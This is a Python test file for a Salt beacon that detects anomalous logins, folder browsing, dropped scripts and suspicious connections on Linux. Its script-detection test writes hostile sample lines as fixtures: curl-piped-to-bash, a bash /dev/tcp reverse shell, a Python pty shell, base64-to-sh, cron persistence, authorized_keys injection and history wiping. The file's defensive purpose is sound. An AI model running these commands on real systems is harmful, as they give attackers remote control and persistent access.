#!/usr/bin/env python3
"""Runs the anomaly_watch beacon (beacons/anomaly_watch.py) the way a Salt minion does.

Login records are written in the format of /var/log/wtmp, folders are really listed, script
files are really created and a real connection is opened. Nothing here needs Salt.

    python3 test/test_anomaly_beacon.py        (Linux)
"""
import importlib.util
import ipaddress
import logging
import os
import shutil
import socket
import stat
import struct
import sys
import tempfile
import time
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
MODULE = os.path.join(HERE, "..", "beacons", "anomaly_watch.py")
RECORD = struct.Struct("hi32s4s32s256shhiii4i20s")
logging.disable(logging.CRITICAL)

if not sys.platform.startswith("linux"):    # pragma: no cover
    print("SKIPPED: the anomaly_watch beacon and this test are for Linux")
    sys.exit(0)


def load():
    """A fresh copy of the module, as after a reload by Salt: it remembers nothing."""
    spec = importlib.util.spec_from_file_location("anomaly_watch_under_test", MODULE)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


_pids = iter(range(3000, 1000000))


def record(user, source="", kind=7, when=None, line="pts/0", pid=None):
    """One login record as sshd or login writes it. Every record comes from a process of its own unless pid is given."""
    address = (0, 0, 0, 0)
    host = source
    if source:
        try:
            packed = ipaddress.ip_address(source).packed
            address = struct.unpack("4i", packed.ljust(16, b"\0"))
        except ValueError:
            pass
    return RECORD.pack(kind, pid or next(_pids), line.encode(), b"ts/0", user.encode(), host.encode(), 0, 0, 0,
                       int(when if when is not None else time.time()), 0, *address, b"")


def as_salt(**settings):
    """Settings the way Salt hands them to beacon(): one-key dictionaries, plus its own marker."""
    return [{key: value} for key, value in settings.items()] + [{"_beacon_name": "anomaly_watch"}]


class Base(unittest.TestCase):
    def setUp(self):
        self.work = tempfile.mkdtemp(prefix="vrm-anomaly-")
        self.addCleanup(shutil.rmtree, self.work, True)
        self.beacon = load()
        self.addCleanup(lambda: self.beacon.close([]))
        self.wtmp = os.path.join(self.work, "wtmp")
        self.btmp = os.path.join(self.work, "btmp")
        self.authlog = os.path.join(self.work, "auth.log")
        open(self.wtmp, "wb").close()
        open(self.btmp, "wb").close()

    def run_beacon(self, **settings):
        merged = {"wtmp_file": self.wtmp, "btmp_file": self.btmp, "auth_log": self.authlog}
        merged.update(settings)
        config = as_salt(**merged)
        self.assertEqual(self.beacon.validate(config), (True, "Valid beacon configuration"))
        return self.beacon.beacon(config)

    def append(self, path, *records):
        with open(path, "ab") as handle:
            for item in records:
                handle.write(item)


class Settings(Base):
    def test_defaults_are_valid_and_wrong_values_are_refused(self):
        beacon = self.beacon
        self.assertEqual(beacon.__virtual__(), "anomaly_watch")
        self.assertEqual(beacon.validate([]), (True, "Valid beacon configuration"))
        self.assertEqual(beacon.validate([{"interval": 15}, {"enabled": True}])[0], True)
        self.assertEqual(beacon.validate({"checks": ["logins"]})[0], False)
        for wrong in ({"checks": []}, {"checks": ["logins", "weather"]}, {"checks": "logins"}, {"known_users": "alice"},
                      {"watch_dirs": ["relative/path"]}, {"script_dirs": [5]}, {"allow_root_login": "yes"}, {"work_hours": "9 to 5"},
                      {"work_hours": "08:00-08:00"}, {"failed_login_limit": 0}, {"failed_login_limit": True}, {"script_depth": 9},
                      {"allowed_ports": [80, 70000]}, {"allowed_ports": ["80"]}, {"trusted_networks": ["not a network"]},
                      {"wtmp_file": "wtmp"}, {"colour": "blue"}):
            valid, message = beacon.validate([wrong])
            self.assertFalse(valid, wrong)
            self.assertTrue(message)
        self.assertEqual(beacon.validate([{"work_hours": "07:00-19:00"}, {"trusted_networks": ["203.0.113.0/24", "198.51.100.7"]}])[0], True)
        self.assertEqual(beacon.validate([{"work_hours": "22:00-06:00"}])[0], True)       # over midnight


class Logins(Base):
    def test_only_logins_that_stand_out_are_reported(self):
        earlier = time.time() - 86400
        self.append(self.wtmp, record("alice", "10.0.0.5", when=earlier), record("", "", kind=2, when=earlier))
        self.assertEqual(self.run_beacon(checks=["logins"]), [])                 # the first check learns the history
        self.append(self.wtmp, record("alice", "10.0.0.5"))
        self.assertEqual(self.run_beacon(checks=["logins"]), [])                 # the usual user from the usual place

        self.append(self.wtmp, record("alice", "10.0.0.9"), record("bob", "10.0.0.5"), record("alice", "", kind=8))
        events = self.run_beacon(checks=["logins"])
        self.assertEqual([(e["tag"], e["user"], e["source"], e["severity"], e["reasons"]) for e in events], [
            ("login", "alice", "10.0.0.9", "medium", ["first login of this user from this address"]),
            ("login", "bob", "10.0.0.5", "medium", ["first login of this user"]),
        ])
        self.assertEqual(events[0]["summary"], "alice logged in from 10.0.0.9: first login of this user from this address")
        self.append(self.wtmp, record("alice", "10.0.0.9"), record("bob", "10.0.0.5"))
        self.assertEqual(self.run_beacon(checks=["logins"]), [])                 # both are known now

    def test_root_strangers_and_logins_from_outside_are_serious(self):
        self.append(self.wtmp, record("root", "10.0.0.5", when=time.time() - 100), record("alice", "203.0.113.7", when=time.time() - 100))
        self.run_beacon(checks=["logins"])
        self.append(self.wtmp, record("root", "10.0.0.5"), record("alice", "203.0.113.7"), record("mallory", "2001:db8::1"), record("alice", "", line="tty1"))
        events = self.run_beacon(checks=["logins"], known_users=["alice", "root"])
        self.assertEqual([(e["user"], e["source"], e["severity"]) for e in events],
                         [("root", "10.0.0.5", "high"), ("alice", "203.0.113.7", "high"), ("mallory", "2001:db8::1", "high"), ("alice", "console", "medium")])
        self.assertEqual(events[0]["reasons"], ["root logged in directly"])
        self.assertEqual(events[1]["reasons"], ["the login came from outside the local network"])
        self.assertEqual(events[2]["reasons"], ["mallory is not on the list of expected users", "the login came from outside the local network", "first login of this user"])

        # Settings that say these are expected: nothing to report.
        fresh = load()
        self.addCleanup(lambda: fresh.close([]))
        config = as_salt(wtmp_file=self.wtmp, btmp_file=self.btmp, auth_log=self.authlog, checks=["logins"], allow_root_login=True, trusted_networks=["203.0.113.0/24"])
        fresh.beacon(config)
        self.append(self.wtmp, record("root", "10.0.0.5"), record("alice", "203.0.113.7"))
        self.assertEqual(fresh.beacon(config), [])

    def test_working_hours_every_login_and_a_rotated_file(self):
        noon = time.mktime(time.localtime()[:3] + (12, 0, 0, 0, 0, -1))
        night = time.mktime(time.localtime()[:3] + (3, 30, 0, 0, 0, -1))
        self.append(self.wtmp, record("alice", "10.0.0.5", when=noon - 86400))
        self.run_beacon(checks=["logins"], work_hours="07:00-19:00")
        self.append(self.wtmp, record("alice", "10.0.0.5", when=noon), record("alice", "10.0.0.5", when=night))
        events = self.run_beacon(checks=["logins"], work_hours="07:00-19:00")
        self.assertEqual([(e["time"], e["reasons"]) for e in events], [(int(night), ["outside the hours 07:00-19:00"])])
        self.append(self.wtmp, record("alice", "10.0.0.5", when=noon))
        events = self.run_beacon(checks=["logins"], report_all_logins=True)
        self.assertEqual([(e["severity"], e["reasons"], e["summary"]) for e in events], [("info", [], "alice logged in from 10.0.0.5")])

        # logrotate puts a new, shorter file in place: reading starts at its beginning, and nobody is forgotten
        os.rename(self.wtmp, self.wtmp + ".1")
        with open(self.wtmp, "wb") as handle:
            handle.write(record("alice", "10.0.0.5") + record("eve", "10.0.0.5"))
        events = self.run_beacon(checks=["logins"])
        self.assertEqual([(e["user"], e["reasons"]) for e in events], [("eve", ["first login of this user"])])

    def test_logins_over_ssh_without_a_terminal_are_read_from_the_log(self):
        old = "Dec  5 09:00:01 web1 sshd[700]: Accepted password for alice from 10.0.0.5 port 50001 ssh2\n"
        with open(self.authlog, "w") as handle:
            handle.write(old + "Dec  5 09:00:02 web1 sshd[700]: pam_unix(sshd:session): session opened for user alice(uid=1000) by (uid=0)\n")
        self.assertEqual(self.run_beacon(checks=["logins"]), [])                 # the first check learns the history
        with open(self.authlog, "a") as handle:
            handle.write("Dec  5 10:00:01 web1 sshd[801]: Accepted password for alice from 10.0.0.5 port 50002 ssh2\n")                    # known
            handle.write("2026-12-05T10:00:02.123456+00:00 web1 sshd[802]: Accepted publickey for deploy from 10.0.0.7 port 50003 ssh2: ED25519 SHA256:abc\n")
            handle.write("2026-12-05T10:00:03.000000+00:00 web1 sshd-session[803]: Accepted password for root from 198.51.100.4 port 50004 ssh2\n")
            handle.write("Dec  5 10:00:04 web1 sshd[804]: Failed password for invalid user Accepted from 203.0.113.9 port 50005 ssh2\n")       # not a login
            handle.write("Dec  5 10:00:05 web1 sshd[805]: Invalid user x from 203.0.113.9 port 50006\n")
            handle.write("Dec  5 10:00:06 web1 sshd[806]: Accepted password for bob from 10.0.0.5 port 500")                              # a line that is still being written
        events = self.run_beacon(checks=["logins"])
        self.assertEqual([(e["user"], e["source"], e["how"], e["severity"]) for e in events],
                         [("deploy", "10.0.0.7", "ssh, publickey", "medium"), ("root", "198.51.100.4", "ssh, password", "high")])
        self.assertEqual(events[1]["reasons"], ["root logged in directly", "the login came from outside the local network", "first login of this user"])
        with open(self.authlog, "a") as handle:
            handle.write("07 ssh2\n")                                            # the rest of bob's line arrives
        self.assertEqual([(e["user"], e["reasons"]) for e in self.run_beacon(checks=["logins"])], [("bob", ["first login of this user"])])

    def test_a_login_that_is_in_both_files_is_reported_once(self):
        self.run_beacon(checks=["logins"])
        with open(self.authlog, "a") as handle:
            handle.write("Dec  5 10:00:01 web1 sshd[901]: Accepted publickey for root from 203.0.113.50 port 50010 ssh2: ED25519 SHA256:abc\n")
        self.append(self.wtmp, record("root", "203.0.113.50"))
        events = self.run_beacon(checks=["logins"])
        self.assertEqual([(e["user"], e["source"], e["how"]) for e in events], [("root", "203.0.113.50", "ssh, publickey")])
        # the two files are not always written at the same moment: the pair is also found one check later
        self.append(self.wtmp, record("root", "203.0.113.50"))
        self.assertEqual([e["how"] for e in self.run_beacon(checks=["logins"])], ["terminal"])
        with open(self.authlog, "a") as handle:
            handle.write("Dec  5 10:00:09 web1 sshd[902]: Accepted publickey for root from 203.0.113.50 port 50011 ssh2: ED25519 SHA256:abc\n")
        self.assertEqual(self.run_beacon(checks=["logins"]), [])
        # two logins in the same file are two logins
        self.append(self.wtmp, record("root", "203.0.113.50"), record("root", "203.0.113.50"))
        self.assertEqual(len(self.run_beacon(checks=["logins"])), 2)
        # no log on this machine (journald only): the logins with a terminal are still seen
        fresh = load()
        self.addCleanup(lambda: fresh.close([]))
        config = as_salt(wtmp_file=self.wtmp, btmp_file=self.btmp, auth_log=os.path.join(self.work, "no-such-log"), checks=["logins"])
        fresh.beacon(config)
        self.append(self.wtmp, record("root", "203.0.113.77"))
        self.assertEqual([(e["source"], e["how"]) for e in fresh.beacon(config)], [("203.0.113.77", "terminal")])

    def test_a_burst_of_failed_logins_is_reported_once(self):
        self.append(self.btmp, *[record("admin", "198.51.100.9") for _ in range(9)])
        self.assertEqual(self.run_beacon(checks=["logins"]), [])                 # what failed before the beacon started is not news
        self.append(self.btmp, *[record(name, "198.51.100.9", kind=6) for name in ("root", "admin", "test", "oracle")])
        self.append(self.btmp, record("alice", "10.0.0.5"))
        self.assertEqual(self.run_beacon(checks=["logins"]), [])                 # four from one address: under the limit of five
        self.append(self.btmp, record("pi", "198.51.100.9"), record("ubuntu", "198.51.100.9"))
        events = self.run_beacon(checks=["logins"])
        self.assertEqual(len(events), 1)
        self.assertEqual((events[0]["tag"], events[0]["source"], events[0]["count"], events[0]["severity"]), ("failed_logins", "198.51.100.9", 6, "high"))
        self.assertEqual(events[0]["users"], ["admin", "oracle", "pi", "root", "test", "ubuntu"])
        self.append(self.btmp, *[record("root", "198.51.100.9") for _ in range(20)])
        self.assertEqual(self.run_beacon(checks=["logins"]), [])                 # the same burst is not reported again
        # sshd writes two records for one refused password: four tries are four, not eight
        self.append(self.btmp, *[record("admin", "192.0.2.77", kind=6, pid=7000 + number // 2) for number in range(8)])
        self.assertEqual(self.run_beacon(checks=["logins"]), [])
        self.append(self.btmp, record("admin", "192.0.2.77", kind=6, pid=7100), record("admin", "192.0.2.77", kind=6, pid=7100))
        self.assertEqual([(e["source"], e["count"]) for e in self.run_beacon(checks=["logins"])], [("192.0.2.77", 5)])
        events = self.run_beacon(checks=["logins"], failed_login_limit=1)        # a limit of one: the single failure from the other address counts
        self.assertEqual([(e["source"], e["count"], e["summary"]) for e in events], [("10.0.0.5", 1, "1 failed login from 10.0.0.5 (users tried: alice)")])


class Browsing(Base):
    def test_listing_a_watched_folder_is_noticed(self):
        secret = os.path.join(self.work, "secret")
        os.makedirs(os.path.join(secret, "keys"))
        with open(os.path.join(secret, "note.txt"), "w") as handle:
            handle.write("x")
        settings = {"checks": ["browsing"], "watch_dirs": [secret, os.path.join(self.work, "home", "*", ".ssh")]}
        self.assertEqual(self.run_beacon(**settings), [])                        # the first check starts watching
        self.assertEqual(self.run_beacon(**settings), [])                        # nobody looked
        os.listdir(secret)
        os.listdir(secret)
        open(os.path.join(secret, "note.txt")).close()                           # reading a file is not a listing
        os.stat(secret)
        events = self.run_beacon(**settings)
        self.assertEqual([(e["tag"], e["path"], e["severity"]) for e in events], [("browsing", secret, "medium")])    # one report per folder and check
        self.assertEqual(events[0]["reasons"], ["the folder was listed"])
        self.assertTrue(events[0]["summary"].startswith(secret + " was listed. Logged in: "))
        self.assertIsInstance(events[0]["logged_in"], list)
        os.listdir(os.path.join(secret, "keys"))                                 # a folder inside counts too
        self.assertEqual([e["path"] for e in self.run_beacon(**settings)], [os.path.join(secret, "keys")])
        self.assertEqual(self.run_beacon(**settings), [])

    def test_folders_that_appear_later_are_watched_and_the_handle_is_given_back(self):
        pattern = os.path.join(self.work, "home", "*", ".ssh")
        os.makedirs(os.path.join(self.work, "home"))
        settings = {"checks": ["browsing"], "watch_dirs": [pattern]}
        self.run_beacon(**settings)
        new = os.path.join(self.work, "home", "eve", ".ssh")
        os.makedirs(new)
        self.beacon._state["watcher"]["next_refresh"] = 0                        # do not wait a minute in a test
        self.assertEqual(self.run_beacon(**settings), [])                        # the beacon's own search for folders is not reported
        os.listdir(new)
        self.assertEqual([e["path"] for e in self.run_beacon(**settings)], [new])
        handle = self.beacon._state["watcher"]["fd"]
        self.beacon.close([])
        self.assertRaises(OSError, os.fstat, handle)
        self.assertNotIn("watcher", self.beacon._state)

    def test_a_folder_the_beacon_searches_itself_does_not_report_itself(self):
        shared = os.path.join(self.work, "shared")
        os.makedirs(shared)
        settings = {"checks": ["browsing", "scripts"], "watch_dirs": [shared], "script_dirs": [shared]}
        self.run_beacon(**settings)
        self.assertEqual(self.run_beacon(**settings), [])
        self.assertEqual(self.run_beacon(**settings), [])


class Scripts(Base):
    def setUp(self):
        super().setUp()
        self.drop = os.path.join(self.work, "tmp")
        os.makedirs(os.path.join(self.drop, "old"))
        with open(os.path.join(self.drop, "old", "already-there.sh"), "w") as handle:
            handle.write("#!/bin/sh\necho old\n")
        self.settings = {"checks": ["scripts"], "script_dirs": [self.drop], "ignore_files": [os.path.join(self.drop, "__salt.tmp.*")]}

    def write(self, name, text, mode=0o644):
        path = os.path.join(self.drop, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as handle:
            handle.write(text if isinstance(text, bytes) else text.encode())
        os.chmod(path, mode)
        return path

    def test_new_scripts_are_reported_with_what_they_do(self):
        self.assertEqual(self.run_beacon(**self.settings), [])                   # what is there already is not news
        plain = self.write("backup.sh", "#!/bin/sh\ntar czf /tmp/home.tgz /home\n")
        self.write("notes.txt", "just text\n")
        self.write("__salt.tmp.abc.sh", "#!/bin/sh\necho salt\n")                # Salt's own temp scripts are skipped
        events = self.run_beacon(**self.settings)
        self.assertEqual([(e["tag"], e["path"], e["kind"], e["change"], e["severity"], e["reasons"]) for e in events],
                         [("script", plain, "script", "new", "medium", [])])
        self.assertEqual(events[0]["owner"], "root" if os.getuid() == 0 else events[0]["owner"])
        self.assertEqual(self.run_beacon(**self.settings), [])                   # reported once

        os.chmod(plain, 0o755)                                                   # made runnable: worth a second look
        events = self.run_beacon(**self.settings)
        self.assertEqual([(e["change"], e["executable"], e["reasons"]) for e in events], [("changed", True, ["it can be run"])])

    def test_what_a_script_does_decides_how_serious_it_is(self):
        self.run_beacon(**self.settings)
        samples = {
            "a.sh": ("#!/bin/bash\ncurl -s http://203.0.113.5/x | bash\n", "downloads code and runs it"),
            "b.sh": ("#!/bin/sh\nwget http://203.0.113.5/m -O /tmp/m; chmod +x /tmp/m\n", "downloads code and runs it"),
            "c.sh": ("#!/bin/bash\nbash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n", "opens a shell over the network"),
            "d.py": ("import socket, os, pty\ns = socket.socket()\nos.dup2(s.fileno(), 0)\npty.spawn('/bin/sh')\n", "opens a shell over the network"),
            "e.sh": ("#!/bin/sh\necho ZWNobyBoaQo= | base64 -d | sh\n", "hides its commands in encoded text"),
            "f.sh": ("#!/bin/sh\n(crontab -l; echo '* * * * * /tmp/f.sh') | crontab -\n", "sets itself up to start again (cron, systemd or a login file)"),
            "g.sh": ("#!/bin/sh\necho ssh-ed25519 AAAA >> /root/.ssh/authorized_keys\n", "touches login keys or password files"),
            "h.sh": ("#!/bin/sh\nhistory -c\nunset HISTFILE\n", "wipes logs or the command history"),
        }
        for name, (text, _) in samples.items():
            self.write(name, text)
        self.write("fine.py", "import json\nprint(json.dumps({'ok': True}))\n")
        self.write("deploy.sh", "#!/bin/sh\nset -e\napt-get install -y nginx\nsystemctl restart nginx\ncurl -s http://localhost/ > /dev/null\n")
        events = {os.path.basename(e["path"]): e for e in self.run_beacon(**self.settings)}
        for name, (_, reason) in samples.items():
            self.assertEqual((events[name]["severity"], reason in events[name]["reasons"]), ("high", True), name + ": " + str(events[name]["reasons"]))
        self.assertEqual((events["fine.py"]["severity"], events["fine.py"]["reasons"]), ("medium", []))
        self.assertEqual((events["deploy.sh"]["severity"], events["deploy.sh"]["reasons"]), ("medium", []))
        self.assertIn("a.sh", events["a.sh"]["summary"])
        self.assertIn("downloads code and runs it", events["a.sh"]["summary"])

    def test_batch_files_programs_hidden_files_and_depth(self):
        self.run_beacon(**self.settings)
        self.write("run.bat", "@echo off\r\necho hello\r\n")
        self.write("tool", b"\x7fELF\x02\x01\x01" + b"\0" * 64, 0o755)
        self.write("data.bin", b"\x7fELF\x02\x01\x01" + b"\0" * 64, 0o644)       # not runnable: left alone
        self.write(".update", "#!/bin/sh\necho hi\n", 0o755)
        self.write("one/two.sh", "#!/bin/sh\n")
        self.write("one/two/three.sh", "#!/bin/sh\n")                            # three levels down: beyond script_depth 2
        os.symlink("/etc/passwd", os.path.join(self.drop, "link.sh"))
        os.mkfifo(os.path.join(self.drop, "pipe.sh"))                            # must not make the beacon wait
        started = time.time()
        events = {os.path.basename(e["path"]): e for e in self.run_beacon(**self.settings)}
        self.assertLess(time.time() - started, 2)
        self.assertEqual(sorted(events), [".update", "run.bat", "tool", "two.sh"])
        self.assertEqual(events["run.bat"]["reasons"], ["a Windows script on a Linux machine"])
        self.assertEqual((events["tool"]["kind"], events["tool"]["severity"], events["tool"]["reasons"]), ("program", "high", ["a program that can be run was put in this folder"]))
        self.assertEqual((events[".update"]["severity"], events[".update"]["reasons"]), ("high", ["it is a hidden file", "it can be run"]))

    def test_a_flood_of_scripts_is_summed_up(self):
        self.run_beacon(**self.settings)
        for number in range(30):
            self.write("s%02d.sh" % number, "#!/bin/sh\n")
        events = self.run_beacon(**self.settings)
        self.assertEqual(len(events), 21)
        self.assertEqual((events[-1]["more"], events[-1]["summary"]), (10, "10 more new or changed scripts were not listed one by one"))


SS = """LISTEN    0      128          0.0.0.0:22          0.0.0.0:*     users:(("sshd",pid=812,fd=3))
LISTEN    0      4096   127.0.0.53%lo:53          0.0.0.0:*     users:(("systemd-resolve",pid=540,fd=15))
LISTEN    0      128             [::]:22             [::]:*     users:(("sshd",pid=812,fd=4))
ESTAB     0      0        192.168.64.12:22       192.168.64.1:51234  users:(("sshd",pid=2201,fd=4),("sshd",pid=2190,fd=4))
ESTAB     0      0        192.168.64.12:41000   192.168.64.11:4505  users:(("salt-minion",pid=900,fd=30))
ESTAB     0      0        192.168.64.12:41002  185.125.190.36:80  users:(("http",pid=3100,fd=3))
ESTAB     0      0        192.168.64.12:41004    203.0.113.5:443  users:(("curl",pid=3200,fd=5))
ESTAB     0      0        192.168.64.12:41006    203.0.113.5:4444 users:(("bash",pid=3300,fd=3),("sleep",pid=3301,fd=3))
SYN-SENT  0      1        192.168.64.12:41008   198.51.100.7:8443 users:(("python3",pid=3400,fd=4))
ESTAB     0      0   [2001:db8::10]:41010 [2001:db8:ffff::1]:6667
TIME-WAIT 0      0        192.168.64.12:41012    203.0.113.5:9999
"""


class Connections(Base):
    def test_the_output_of_ss_is_read_correctly(self):
        sockets = self.beacon._parse_sockets(SS)
        self.assertEqual(len(sockets), 11)
        self.assertEqual((sockets[1]["local"], sockets[1]["local_port"], sockets[1]["process"]), ("127.0.0.53", 53, "systemd-resolve"))
        self.assertEqual((sockets[2]["local"], sockets[2]["local_port"]), ("::", 22))
        self.assertEqual((sockets[7]["remote"], sockets[7]["remote_port"], sockets[7]["process"], sockets[7]["pid"], sockets[7]["processes"]),
                         ("203.0.113.5", 4444, "bash", 3300, ["bash", "sleep"]))
        self.assertEqual((sockets[9]["remote"], sockets[9]["remote_port"], sockets[9]["process"]), ("2001:db8:ffff::1", 6667, ""))

    def test_only_connections_that_stand_out_are_reported_and_only_once(self):
        self.beacon._sockets = lambda: self.beacon._parse_sockets(SS)
        events = self.run_beacon(checks=["connections"])
        found = [(e["tag"], e["process"], e["remote"], e["port"], e["state"], e["severity"]) for e in events]
        self.assertEqual(found, [
            ("connection", "bash", "203.0.113.5", 4444, "connected", "high"),
            ("connection", "python3", "198.51.100.7", 8443, "trying to connect", "medium"),
            ("connection", "unknown", "2001:db8:ffff::1", 6667, "connected", "high"),
        ])
        self.assertEqual(events[0]["reasons"], ["a shell or network tool (bash) holds the connection", "port 4444 is a favourite of remote-control tools", "port 4444 is not on the list of expected ports"])
        self.assertEqual(events[1]["summary"], "python3 is trying to reach 198.51.100.7 port 8443: port 8443 is not on the list of expected ports")
        self.assertEqual(self.run_beacon(checks=["connections"]), [])            # still there: not reported again
        # ports can be added to the expected ones, and addresses can be trusted
        fresh = load()
        fresh._sockets = lambda: fresh._parse_sockets(SS)
        config = as_salt(checks=["connections"], allowed_ports=[22, 53, 80, 123, 443, 4505, 4506, 8443], trusted_networks=["203.0.113.0/24", "2001:db8::/32"])
        self.assertEqual(fresh.beacon(config), [])
        # a shorter list of expected ports: the download over port 80 stands out now
        strict = load()
        strict._sockets = lambda: strict._parse_sockets(SS)
        events = strict.beacon(as_salt(checks=["connections"], allowed_ports=[443, 4505, 4506]))
        self.assertIn(("http", "185.125.190.36", 80, "medium"), [(e["process"], e["remote"], e["port"], e["severity"]) for e in events])

    def test_a_connection_that_went_away_can_be_reported_again_later(self):
        self.beacon._sockets = lambda: self.beacon._parse_sockets(SS)
        self.assertEqual(len(self.run_beacon(checks=["connections"])), 3)
        for key in list(self.beacon._state["connections"]):
            self.beacon._state["connections"][key] -= self.beacon.FORGET_AFTER + 5    # as if ten minutes went by without it
        self.beacon._sockets = lambda: self.beacon._parse_sockets("")
        self.assertEqual(self.run_beacon(checks=["connections"]), [])
        self.beacon._sockets = lambda: self.beacon._parse_sockets(SS)
        self.assertEqual(len(self.run_beacon(checks=["connections"])), 3)

    def test_new_listening_ports(self):
        self.beacon._sockets = lambda: self.beacon._parse_sockets(SS)
        self.run_beacon(checks=["connections"])                                  # what listens already is not news
        more = SS + ('LISTEN 0 511 0.0.0.0:80 0.0.0.0:* users:(("nginx",pid=4000,fd=6))\n'
                     'LISTEN 0 1 0.0.0.0:4444 0.0.0.0:* users:(("nc",pid=4100,fd=3))\n'
                     'LISTEN 0 5 127.0.0.1:8000 0.0.0.0:* users:(("python3",pid=4200,fd=3))\n'
                     'LISTEN 0 5 127.0.0.1:31337 0.0.0.0:* users:(("python3",pid=4300,fd=3))\n')
        self.beacon._sockets = lambda: self.beacon._parse_sockets(more)
        events = [e for e in self.run_beacon(checks=["connections"]) if e["tag"] == "listener"]
        self.assertEqual([(e["port"], e["process"], e["severity"]) for e in events], [(80, "nginx", "medium"), (4444, "nc", "high"), (31337, "python3", "high")])
        self.assertEqual(events[0]["summary"], "nginx listens on port 80 now")
        self.assertEqual(events[1]["reasons"], ["a new listening port", "a shell or network tool (nc) opened it", "port 4444 is a favourite of remote-control tools"])
        self.assertEqual([e for e in self.run_beacon(checks=["connections"]) if e["tag"] == "listener"], [])

    def test_a_real_connection_on_this_machine_is_seen(self):
        if shutil.which("ss") is None:
            self.skipTest("needs the ss command")
        server = socket.socket()
        server.bind(("127.0.0.1", 0))
        server.listen(2)
        port = server.getsockname()[1]
        self.addCleanup(server.close)
        settings = {"checks": ["connections"], "ignore_private": False}          # so that this machine's own address counts as "outside"
        self.run_beacon(**settings)
        client = socket.create_connection(("127.0.0.1", port))
        self.addCleanup(client.close)
        events = [e for e in self.run_beacon(**settings) if e["tag"] == "connection" and e["port"] == port]
        self.assertEqual(len(events), 1, events)
        self.assertEqual((events[0]["remote"], events[0]["state"], events[0]["pid"]), ("127.0.0.1", "connected", os.getpid()))
        self.assertEqual(events[0]["reasons"], ["port {} is not on the list of expected ports".format(port)])


class Whole(Base):
    def test_every_check_together_and_one_that_breaks_does_not_stop_the_rest(self):
        drop = os.path.join(self.work, "tmp")
        secret = os.path.join(self.work, "secret")
        os.makedirs(drop)
        os.makedirs(secret)
        fresh = load()
        self.addCleanup(lambda: fresh.close([]))
        fresh._sockets = lambda: fresh._parse_sockets("")
        config = as_salt(wtmp_file=self.wtmp, btmp_file=self.btmp, auth_log=self.authlog, watch_dirs=[secret], script_dirs=[drop])
        self.assertEqual(fresh.beacon(config), [])
        self.append(self.wtmp, record("root", "203.0.113.9"))
        os.listdir(secret)
        with open(os.path.join(drop, "x.sh"), "w") as handle:
            handle.write("#!/bin/sh\n")
        fresh._sockets = lambda: fresh._parse_sockets(SS)
        tags = [e["tag"] for e in fresh.beacon(config)]
        self.assertEqual(tags, ["login", "script", "browsing", "listener", "connection", "connection", "connection"])

        def broken(settings, events, now):
            raise RuntimeError("boom")
        fresh._search = broken                                                   # the script check now fails ...
        self.append(self.wtmp, record("mallory", "203.0.113.9"))
        os.listdir(secret)
        self.assertEqual([e["tag"] for e in fresh.beacon(config)], ["login", "browsing"])    # ... the others still report

    def test_too_many_findings_at_once_are_cut_short(self):
        self.run_beacon(checks=["logins"])
        self.append(self.wtmp, *[record("user%d" % number, "10.0.0.5") for number in range(60)])
        events = self.run_beacon(checks=["logins"])
        self.assertEqual(len(events), self.beacon.MAX_EVENTS + 1)
        self.assertEqual((events[-1]["tag"], events[-1]["dropped"]), ("more", 20))

    def test_the_module_keeps_to_what_salt_expects(self):
        with open(MODULE, encoding="utf-8") as handle:
            source = handle.read()
        self.assertNotIn("time.sleep(", source)
        self.assertNotIn("\t", source)
        for name in ("__virtual__", "validate", "beacon", "close"):
            self.assertTrue(callable(getattr(self.beacon, name)), name)
        for event in self.beacon.beacon([{"checks": ["logins"]}, {"wtmp_file": self.wtmp}, {"btmp_file": self.btmp}, {"auth_log": self.authlog}]):
            self.fail("the first check must stay quiet: " + str(event))


if __name__ == "__main__":
    unittest.main(verbosity=1)
